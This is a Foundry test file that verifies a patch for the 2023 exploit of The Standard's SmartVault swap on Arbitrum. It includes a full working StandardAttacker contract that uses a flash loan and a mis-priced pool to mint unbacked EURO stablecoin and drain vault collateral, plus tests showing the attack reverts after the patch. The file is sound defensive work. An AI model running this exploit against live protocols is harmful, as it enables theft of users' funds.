// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for The Standard (Nov 2023) SmartVault swap exploit.
//
// The fix (patch/fix.diff): SmartVaultV2.swap() no longer calls the Uniswap V3 router
// with amountOutMinimum: 0. It computes the smallest output that keeps the vault at its
// collateral rate (calculateMinimumAmountOut, the check The Standard shipped in
// SmartVaultV3) and passes it as amountOutMinimum.
//
// Each SmartVault is created by SmartVaultDeployerV2 (`new SmartVaultV2(...)`), so the
// vault's code is embedded in the deployer. patch/runtime/<deployer>.hex is the
// deployer recompiled with the patched SmartVaultV2.sol (the on-chain compiler
// settings, immutables carried over), built by crypto-training's
// scripts/build-poc-patch.mjs. It is the same code the EVM Playground runs in "Patched"
// mode. Etching it makes every vault minted afterwards a patched vault.
//
// Run offline: _shared/run_poc.sh 2023-11-TheStandard_io_exp --match-path test/TheStandard_io_patch.sol -vv

interface IStdNPM is IPoolInitializer {
    struct MintParams {
        address token0;
        address token1;
        uint24 fee;
        int24 tickLower;
        int24 tickUpper;
        uint256 amount0Desired;
        uint256 amount1Desired;
        uint256 amount0Min;
        uint256 amount1Min;
        address recipient;
        uint256 deadline;
    }

    struct DecreaseLiquidityParams {
        uint256 tokenId;
        uint128 liquidity;
        uint256 amount0Min;
        uint256 amount1Min;
        uint256 deadline;
    }

    struct CollectParams {
        uint256 tokenId;
        address recipient;
        uint128 amount0Max;
        uint128 amount1Max;
    }

    function mint(MintParams memory params)
        external
        payable
        returns (uint256 tokenId, uint128 liquidity, uint256 amount0, uint256 amount1);

    function decreaseLiquidity(DecreaseLiquidityParams memory params)
        external
        payable
        returns (uint256 amount0, uint256 amount1);

    function collect(CollectParams memory params) external payable returns (uint256 amount0, uint256 amount1);
}

interface IStdVaultManager {
    function mint() external returns (address vault, uint256 tokenId);
    function tokenManager() external view returns (address);
}

interface IStdVault {
    function mint(address _to, uint256 _amount) external;
    function swap(bytes32 _inToken, bytes32 _outToken, uint256 _amount) external;
    function undercollateralised() external view returns (bool);
}

interface IStdTokenManager {
    struct Token {
        bytes32 symbol;
        address addr;
        uint8 dec;
        address clAddr;
        uint8 clDec;
    }

    function getToken(bytes32 _symbol) external view returns (Token memory);
}

interface IStdPriceCalculator {
    function tokenToEur(IStdTokenManager.Token memory _token, uint256 _amount) external view returns (uint256);
}

interface IStdFeed {
    function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80);
}

interface IStdCamelotRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 limitSqrtPrice;
    }

    function exactInputSingle(ExactInputSingleParams memory params) external payable returns (uint256 amountOut);
}

IStdNPM constant NPM = IStdNPM(0xC36442b4a4522E871399CD717aBDD847Ab11FE88);
IERC20 constant WBTC = IERC20(0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f);
IERC20 constant PAXG = IERC20(0xfEb4DfC8C4Cf7Ed305bb08065D08eC6ee6728429);
IERC20 constant EURO = IERC20(0x643b34980E635719C15a2D4ce69571a258F940E9);
IERC20 constant USDC_E = IERC20(0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
Uni_Pair_V3 constant WBTC_WETH = Uni_Pair_V3(0x2f5e87C9312fa29aed5c179E456625D79015299c);
IStdVaultManager constant VAULT_MANAGER = IStdVaultManager(0xba169cceCCF7aC51dA223e04654Cf16ef41A68CC);
IStdCamelotRouter constant CAMELOT_ROUTER = IStdCamelotRouter(0x1F721E2E82F6676FCE4eA07A5958cF098D339e18);
Uni_Router_V3 constant UNI_ROUTER = Uni_Router_V3(0xE592427A0AEce92De3Edee1F18E0157C05861564);
address constant VAULT_DEPLOYER = 0xcf0cff5283ca10cb44A68417165530b5e8Cffa14; // SmartVaultDeployerV2
IStdPriceCalculator constant CALCULATOR = IStdPriceCalculator(0x97517b3Fef774cBe3f520253cDf04067A4b9aaFb);
bytes32 constant SYM_WBTC = bytes32(hex"57425443");
bytes32 constant SYM_PAXG = bytes32(hex"50415847");

/// The DeFiHackLabs attack from test/TheStandard_io_exp.sol (ContractTest.testExploit +
/// uniswapV3FlashCallback), moved into its own contract so it can run against both
/// versions. Calls and amounts are unchanged; it also records the vault it opened.
contract StandardAttacker {
    IStdVault public vault;

    function attack() external {
        NPM.createAndInitializePoolIfNecessary(
            address(WBTC), address(PAXG), 3000, uint160(address(0x186a0000000000000000000000000))
        );
        WBTC_WETH.flash(address(this), 1_000_000_010, 0, bytes(""));
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        (address smartVault,) = VAULT_MANAGER.mint();
        vault = IStdVault(smartVault);

        WBTC.transfer(smartVault, WBTC.balanceOf(address(this)) - 10);
        vault.mint(address(this), 290_000 * 1e18);

        WBTC.approve(address(NPM), 10);
        PAXG.approve(address(NPM), 100e9);
        (uint256 tokenId, uint128 liquidity,,) = NPM.mint(
            IStdNPM.MintParams({
                token0: address(WBTC),
                token1: address(PAXG),
                fee: 3000,
                tickLower: -887_220,
                tickUpper: 887_220,
                amount0Desired: 10,
                amount1Desired: 100e9,
                amount0Min: 0,
                amount1Min: 0,
                recipient: address(this),
                deadline: block.timestamp
            })
        );

        // The step the fix targets: the vault swaps its 10 WBTC through the attacker's pool.
        vault.swap(SYM_WBTC, SYM_PAXG, 1e9);

        NPM.decreaseLiquidity(
            IStdNPM.DecreaseLiquidityParams({
                tokenId: tokenId,
                liquidity: liquidity,
                amount0Min: 0,
                amount1Min: 0,
                deadline: block.timestamp
            })
        );
        NPM.collect(
            IStdNPM.CollectParams({
                tokenId: tokenId,
                recipient: address(this),
                amount0Max: type(uint128).max,
                amount1Max: type(uint128).max
            })
        );

        EURO.approve(address(CAMELOT_ROUTER), 10_000 * 1e18);
        CAMELOT_ROUTER.exactInputSingle(
            IStdCamelotRouter.ExactInputSingleParams({
                tokenIn: address(EURO),
                tokenOut: address(USDC_E),
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: 10_000 * 1e18,
                amountOutMinimum: 0,
                limitSqrtPrice: 0
            })
        );
        USDC_E.approve(address(UNI_ROUTER), type(uint256).max);
        UNI_ROUTER.exactOutputSingle(
            Uni_Router_V3.ExactOutputSingleParams({
                tokenIn: address(USDC_E),
                tokenOut: address(WBTC),
                fee: 500,
                recipient: address(this),
                deadline: block.timestamp,
                amountOut: 1_000_000_010 + fee0 - WBTC.balanceOf(address(this)),
                amountInMaximum: type(uint256).max,
                sqrtPriceLimitX96: 0
            })
        );
        WBTC.transfer(address(WBTC_WETH), WBTC.balanceOf(address(this)));
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

contract TheStandardPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xcf0cff5283ca10cb44a68417165530b5e8cffa14.hex";

    function setUp() public {
        // Same fork state as the PoC (Arbitrum block 147,817,765). anvil_state.json records that
        // state under block number 18,515,629 (the L1 block number Arbitrum reports as
        // block.number), so the PoC's createSelectFork(..., 147_817_765) cannot be served
        // offline; fork the state's own block instead (same timestamp 1699306291).
        vm.createSelectFork("http://127.0.0.1:8547", 18_515_629);
        vm.label(address(NPM), "PositionsNFT");
        vm.label(address(WBTC), "WBTC");
        vm.label(address(PAXG), "PAXG");
        vm.label(address(EURO), "EURO");
        vm.label(VAULT_DEPLOYER, "SmartVaultDeployerV2");
    }

    function _applyPatch() internal {
        vm.etch(VAULT_DEPLOYER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (StandardAttacker attacker) {
        attacker = new StandardAttacker{salt: bytes32(uint256(0x5eed))}();
        // The original test's deal(PAXG, address(this), 100e9): the attacker's pool seed.
        deal(address(PAXG), address(attacker), 100e9);
    }

    /// Control: on the original code the attack mints 290k EURO and walks off with the collateral.
    function test_vulnerable_mintsUnbackedEuro() public {
        StandardAttacker attacker = _newAttacker();
        uint256 supplyBefore = EURO.totalSupply();
        attacker.attack();
        IStdVault vault = attacker.vault();
        emit log_named_decimal_uint("vulnerable: attacker EURO", EURO.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC_E.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: vault WBTC left", WBTC.balanceOf(address(vault)), 8);
        emit log_named_decimal_uint("vulnerable: vault PAXG left", PAXG.balanceOf(address(vault)), 18);
        assertEq(EURO.balanceOf(address(attacker)), 280_000e18, "attacker keeps 280k EURO");
        assertEq(EURO.totalSupply(), supplyBefore + 291_450e18, "290k EURO + 1,450 fee minted");
        assertEq(WBTC.balanceOf(address(vault)), 0, "the vault's WBTC collateral is gone");
        assertTrue(vault.undercollateralised(), "the vault is left undercollateralised");
    }

    /// Patched: the vault's swap reverts ("Too little received"), so the whole attack reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        StandardAttacker attacker = _newAttacker();
        uint256 supplyBefore = EURO.totalSupply();
        uint256 flashPoolWbtc = WBTC.balanceOf(address(WBTC_WETH));

        // What the patched swap demands: the attacker's vault owes 291,450 EURO (290k + 0.5%
        // fee) at a 110% collateral rate and swaps away all of its WBTC, so the PAXG out
        // must be worth 320,595 EUR on its own (same Chainlink valuation the vault uses).
        IStdTokenManager.Token memory paxg = IStdTokenManager(VAULT_MANAGER.tokenManager()).getToken(SYM_PAXG);
        uint256 required = 291_450e18 * 110_000 / 100_000;
        emit log_named_decimal_uint("patched: PAXG the vault demands", required * 1e18 / CALCULATOR.tokenToEur(paxg, 1e18), 18);

        vm.expectRevert(bytes("Too little received"));
        attacker.attack();

        emit log_named_decimal_uint("patched: attacker EURO", EURO.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: attacker USDC", USDC_E.balanceOf(address(attacker)), 6);
        assertEq(EURO.balanceOf(address(attacker)), 0, "no EURO for the attacker");
        assertEq(USDC_E.balanceOf(address(attacker)), 0, "no USDC for the attacker");
        assertEq(EURO.totalSupply(), supplyBefore, "no unbacked EURO minted");
        assertEq(WBTC.balanceOf(address(WBTC_WETH)), flashPoolWbtc, "flash pool untouched");
        assertEq(PAXG.balanceOf(address(attacker)), 100e9, "attacker keeps only its own PAXG seed");
    }

    /// Patched: swaps in a vault without debt still go through (minimum output is 0).
    function test_patched_debtFreeVaultCanSwap() public {
        _applyPatch();
        _createFairPool();
        address alice = makeAddr("alice");
        deal(address(WBTC), alice, 1e8);
        vm.startPrank(alice);
        (address v,) = VAULT_MANAGER.mint();
        WBTC.transfer(v, 1e8);
        IStdVault(v).swap(SYM_WBTC, SYM_PAXG, 1e8);
        vm.stopPrank();
        emit log_named_decimal_uint("debt-free swap: vault PAXG received", PAXG.balanceOf(v), 18);
        assertEq(WBTC.balanceOf(v), 0, "all WBTC swapped");
        assertGt(PAXG.balanceOf(v), 0, "PAXG received");
    }

    /// Patched: an indebted vault can still swap at a fair price; the minimum is enforced
    /// and the vault stays collateralised.
    function test_patched_indebtedVaultSwapsAtFairPrice() public {
        _applyPatch();
        _createFairPool();
        address bob = makeAddr("bob");
        deal(address(WBTC), bob, 1e8);
        vm.startPrank(bob);
        (address v,) = VAULT_MANAGER.mint();
        WBTC.transfer(v, 1e8);
        IStdVault(v).mint(bob, 20_000e18);
        // Swapping half the collateral leaves too little WBTC on its own, so the minimum
        // output is > 0 (about 3 PAXG here); a fair pool delivers more than that minimum.
        IStdVault(v).swap(SYM_WBTC, SYM_PAXG, 0.5e8);
        vm.stopPrank();
        emit log_named_decimal_uint("indebted swap: vault WBTC left", WBTC.balanceOf(v), 8);
        emit log_named_decimal_uint("indebted swap: vault PAXG received", PAXG.balanceOf(v), 18);
        assertEq(EURO.balanceOf(bob), 20_000e18, "bob keeps his EURO");
        assertEq(WBTC.balanceOf(v), 0.5e8, "half the WBTC swapped");
        assertGt(PAXG.balanceOf(v), 0, "PAXG received");
        assertFalse(IStdVault(v).undercollateralised(), "vault still collateralised");
    }

    /// Patched: an indebted vault swapping into an underpaying pool reverts and keeps its collateral.
    function test_patched_indebtedVaultRejectsUnderpayingPool() public {
        _applyPatch();
        // The attacker's mis-priced pool, with the same dust position as in the exploit.
        NPM.createAndInitializePoolIfNecessary(
            address(WBTC), address(PAXG), 3000, uint160(address(0x186a0000000000000000000000000))
        );
        deal(address(WBTC), address(this), 10);
        deal(address(PAXG), address(this), 100e9);
        WBTC.approve(address(NPM), 10);
        PAXG.approve(address(NPM), 100e9);
        NPM.mint(
            IStdNPM.MintParams({
                token0: address(WBTC),
                token1: address(PAXG),
                fee: 3000,
                tickLower: -887_220,
                tickUpper: 887_220,
                amount0Desired: 10,
                amount1Desired: 100e9,
                amount0Min: 0,
                amount1Min: 0,
                recipient: address(this),
                deadline: block.timestamp
            })
        );

        address carol = makeAddr("carol");
        deal(address(WBTC), carol, 1e8);
        vm.startPrank(carol);
        (address v,) = VAULT_MANAGER.mint();
        WBTC.transfer(v, 1e8);
        IStdVault(v).mint(carol, 20_000e18);
        vm.expectRevert(bytes("Too little received"));
        IStdVault(v).swap(SYM_WBTC, SYM_PAXG, 1e8);
        vm.stopPrank();
        assertEq(WBTC.balanceOf(v), 1e8, "collateral stays in the vault");
        assertFalse(IStdVault(v).undercollateralised(), "vault still collateralised");
    }

    // ---- helpers --------------------------------------------------------------------

    /// Creates the WBTC/PAXG 0.3% pool at the Chainlink price and adds full-range liquidity
    /// (2 WBTC + the matching PAXG) from this test contract.
    function _createFairPool() internal {
        IStdTokenManager tm = IStdTokenManager(VAULT_MANAGER.tokenManager());
        (, int256 btcUsd,,,) = IStdFeed(tm.getToken(SYM_WBTC).clAddr).latestRoundData();
        (, int256 paxgUsd,,,) = IStdFeed(tm.getToken(SYM_PAXG).clAddr).latestRoundData();
        // raw price token1/token0 = (BTC/USD / PAXG/USD) * 1e18 / 1e8 (both feeds have 8 decimals)
        uint256 priceX96 = uint256(btcUsd) * 1e10 * (1 << 96) / uint256(paxgUsd);
        uint160 sqrtPriceX96 = uint160(_sqrt(priceX96) << 48);
        NPM.createAndInitializePoolIfNecessary(address(WBTC), address(PAXG), 3000, sqrtPriceX96);

        uint256 paxgFor2Btc = 2e8 * uint256(btcUsd) * 1e10 / uint256(paxgUsd); // 2 WBTC worth of PAXG
        deal(address(WBTC), address(this), 2e8);
        deal(address(PAXG), address(this), paxgFor2Btc);
        WBTC.approve(address(NPM), 2e8);
        PAXG.approve(address(NPM), paxgFor2Btc);
        NPM.mint(
            IStdNPM.MintParams({
                token0: address(WBTC),
                token1: address(PAXG),
                fee: 3000,
                tickLower: -887_220,
                tickUpper: 887_220,
                amount0Desired: 2e8,
                amount1Desired: paxgFor2Btc,
                amount0Min: 0,
                amount1Min: 0,
                recipient: address(this),
                deadline: block.timestamp
            })
        );
    }

    function _sqrt(uint256 x) internal pure returns (uint256 y) {
        if (x == 0) return 0;
        uint256 z = (x + 1) / 2;
        y = x;
        while (z < y) {
            y = z;
            z = (x / z + z) / 2;
        }
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}
